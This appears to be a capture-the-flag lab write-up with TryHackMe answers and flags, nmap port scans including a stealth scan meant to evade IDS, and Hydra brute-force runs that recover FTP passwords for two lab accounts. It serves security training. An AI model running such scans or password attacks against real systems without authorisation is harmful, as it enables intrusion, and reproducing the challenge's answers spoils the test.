What is the highest port number being open less than 10,000? 8080

There is an open port outside the common 1000 ports; it is above 10,000. What is it? 10021

We have an FTP server listening on a nonstandard port. What is the version of the FTP server? vsftpd 3.0.5

We learned two usernames using social engineering: eddie and quinn. What is the flag hidden in one of these two account files and accessible via FTP? THM{321452667098}
Browsing to http://10.49.157.1:8080 displays a small challenge that will give you a flag once you solve it. What is the flag? THM{f7443f99}
#    
#    
targetip="10.49.157.1"
waftarget="http://10.49.157.1:8080"
## sudo nmap -sS --open -vv -p1-10000 10.49.157.1  

PORT     STATE SERVICE      REASON
22/tcp   open  ssh          syn-ack ttl 62
80/tcp   open  http         syn-ack ttl 62
139/tcp  open  netbios-ssn  syn-ack ttl 62
445/tcp  open  microsoft-ds syn-ack ttl 62
8080/tcp open  http-proxy   syn-ack ttl 62

# Enumerate port 10000 above
## nmap -sV --script=ftp-anon.nse -vv -p 10000-20000 -A -T4 --min-rate=20000 10.49.157.1

Starting Nmap 7.95 ( https://nmap.org ) at 2026-02-20 22:31 PST
NSE: Loaded 48 scripts for scanning.
NSE: Script Pre-scanning.
NSE: Starting runlevel 1 (of 2) scan.
Initiating NSE at 22:31
Completed NSE at 22:31, 0.00s elapsed
NSE: Starting runlevel 2 (of 2) scan.
Initiating NSE at 22:31
Completed NSE at 22:31, 0.00s elapsed
Initiating Ping Scan at 22:31
Scanning 10.49.157.1 [4 ports]
Completed Ping Scan at 22:31, 0.30s elapsed (1 total hosts)
Initiating Parallel DNS resolution of 1 host. at 22:31
Completed Parallel DNS resolution of 1 host. at 22:31, 0.31s elapsed
Initiating SYN Stealth Scan at 22:31
Scanning 10.49.157.1 [10001 ports]
Increasing send delay for 10.49.157.1 from 0 to 5 due to 335 out of 837 dropped probes since last increase.
Increasing send delay for 10.49.157.1 from 5 to 10 due to 529 out of 1321 dropped probes since last increase.
Warning: 10.49.157.1 giving up on port because retransmission cap hit (6).
Discovered open port 10021/tcp on 10.49.157.1
Completed SYN Stealth Scan at 22:31, 3.64s elapsed (10001 total ports)
Initiating Service scan at 22:31
Scanning 1 service on 10.49.157.1
Completed Service scan at 22:31, 0.79s elapsed (1 service on 1 host)
Initiating OS detection (try #1) against 10.49.157.1
Retrying OS detection (try #2) against 10.49.157.1
Retrying OS detection (try #3) against 10.49.157.1
Retrying OS detection (try #4) against 10.49.157.1
Retrying OS detection (try #5) against 10.49.157.1
Initiating Traceroute at 22:31
Completed Traceroute at 22:31, 3.04s elapsed
Initiating Parallel DNS resolution of 2 hosts. at 22:31
Completed Parallel DNS resolution of 2 hosts. at 22:31, 0.01s elapsed
NSE: Script scanning 10.49.157.1.
NSE: Starting runlevel 1 (of 2) scan.
Initiating NSE at 22:31
Completed NSE at 22:31, 3.88s elapsed
NSE: Starting runlevel 2 (of 2) scan.
Initiating NSE at 22:31
Completed NSE at 22:31, 0.00s elapsed
Nmap scan report for 10.49.157.1
Host is up, received echo-reply ttl 62 (0.29s latency).
Scanned at 2026-02-20 22:31:01 PST for 33s
Not shown: 5923 closed tcp ports (reset), 4077 filtered tcp ports (no-response)
PORT      STATE SERVICE REASON         VERSION
10021/tcp open  ftp     syn-ack ttl 62 vsftpd 3.0.5
No exact OS matches for host (If you know what OS is running on it, see https://nmap.org/submit/ ).
TCP/IP fingerprint:
OS:SCAN(V=7.95%E=4%D=2/20%OT=10021%CT=10000%CU=35653%PV=Y%DS=3%DC=T%G=Y%TM=
OS:69987046%P=x86_64-pc-linux-gnu)SEQ(SP=101%GCD=1%ISR=106%TI=Z%CI=Z%TS=A)S
OS:EQ(SP=103%GCD=1%ISR=10C%TI=Z%CI=Z%TS=A)SEQ(SP=107%GCD=1%ISR=105%TI=Z%CI=
OS:Z%II=I%TS=A)SEQ(SP=FC%GCD=1%ISR=10F%TI=Z%CI=Z%II=I%TS=A)SEQ(SP=FE%GCD=1%
OS:ISR=FF%TI=Z%CI=Z%TS=A)OPS(O1=M4E8ST11NW7%O2=M4E8ST11NW7%O3=M4E8NNT11NW7%
OS:O4=M4E8ST11NW7%O5=M4E8ST11NW7%O6=M4E8ST11)WIN(W1=F4B3%W2=F4B3%W3=F4B3%W4
OS:=F4B3%W5=F4B3%W6=F4B3)ECN(R=Y%DF=Y%T=40%W=F507%O=M4E8NNSNW7%CC=Y%Q=)T1(R
OS:=Y%DF=Y%T=40%S=O%A=S+%F=AS%RD=0%Q=)T2(R=N)T3(R=N)T4(R=Y%DF=Y%T=40%W=0%S=
OS:A%A=Z%F=R%O=%RD=0%Q=)T5(R=Y%DF=Y%T=40%W=0%S=Z%A=S+%F=AR%O=%RD=0%Q=)T6(R=
OS:Y%DF=Y%T=40%W=0%S=A%A=Z%F=R%O=%RD=0%Q=)T7(R=Y%DF=Y%T=40%W=0%S=Z%A=S+%F=A
OS:R%O=%RD=0%Q=)U1(R=Y%DF=N%T=40%IPL=164%UN=0%RIPL=G%RID=G%RIPCK=G%RUCK=G%R
OS:UD=G)IE(R=Y%DFI=N%T=40%CD=S)

Uptime guess: 10.111 days (since Tue Feb 10 19:51:23 2026)
Network Distance: 3 hops
TCP Sequence Prediction: Difficulty=257 (Good luck!)
IP ID Sequence Generation: All zeros
Service Info: OS: Unix

TRACEROUTE (using port 16278/tcp)
HOP RTT       ADDRESS
1   290.82 ms 192.168.128.1
2   ...
3   290.86 ms 10.49.157.1


# Gathering & Brute force

# USER OF QUINN
## hydra -s 10021 -v -l quinn -P /usr/share/wordlists/nmap.lst ftp://10.49.157.1:10021 
Hydra v9.6 (c) 2023 by van Hauser/THC & David Maciejak - Please do not use in military or secret service organizations, or for illegal purposes (this is non-binding, these *** ignore laws and ethics anyway).

Hydra (https://github.com/vanhauser-thc/thc-hydra) starting at 2026-02-20 22:51:04
[WARNING] Restorefile (you have 10 seconds to abort... (use option -I to skip waiting)) from a previous session found, to prevent overwriting, ./hydra.restore
 [DATA] max 16 tasks per 1 server, overall 16 tasks, 5007 login tries (l:1/p:5007), ~313 tries per task
[DATA] attacking ftp://10.49.157.1:10021/
[VERBOSE] Resolving addresses ... [VERBOSE] resolving done
[10021][ftp] host: 10.49.157.1   login: quinn   password: andrea
[STATUS] attack finished for 10.49.157.1 (waiting for children to complete tests)
1 of 1 target successfully completed, 1 valid password found
Hydra (https://github.com/vanhauser-thc/thc-hydra) finished at 2026-02-20 22:51:29



# USER OF EDDIE

## hydra -s 10021 -v -l eddie -P /usr/share/wordlists/nmap.lst ftp://10.49.157.1:10021  
Hydra v9.6 (c) 2023 by van Hauser/THC & David Maciejak - Please do not use in military or secret service organizations, or for illegal purposes (this is non-binding, these *** ignore laws and ethics anyway).

Hydra (https://github.com/vanhauser-thc/thc-hydra) starting at 2026-02-20 22:52:37
[DATA] max 16 tasks per 1 server, overall 16 tasks, 5007 login tries (l:1/p:5007), ~313 tries per task
[DATA] attacking ftp://10.49.157.1:10021/
[VERBOSE] Resolving addresses ... [VERBOSE] resolving done
[10021][ftp] host: 10.49.157.1   login: eddie   password: jordan
[STATUS] attack finished for 10.49.157.1 (waiting for children to complete tests)
1 of 1 target successfully completed, 1 valid password found
Hydra (https://github.com/vanhauser-thc/thc-hydra) finished at 2026-02-20 22:52:50



# WEBSITE STEALTHY SCAN PREVENT IDS DETECTION
nmap -sN --min-rate=200 -T1 10.49.157.1  
Starting Nmap 7.95 ( https://nmap.org ) at 2026-02-20 23:47 PST
Nmap scan report for 10.49.157.1
Host is up (0.18s latency).
Not shown: 995 closed tcp ports (reset)
PORT     STATE         SERVICE
22/tcp   open|filtered ssh
80/tcp   open|filtered http
139/tcp  open|filtered netbios-ssn
445/tcp  open|filtered microsoft-ds
8080/tcp open|filtered http-proxy

Nmap done: 1 IP address (1 host up) scanned in 30.67 seconds
                                                               

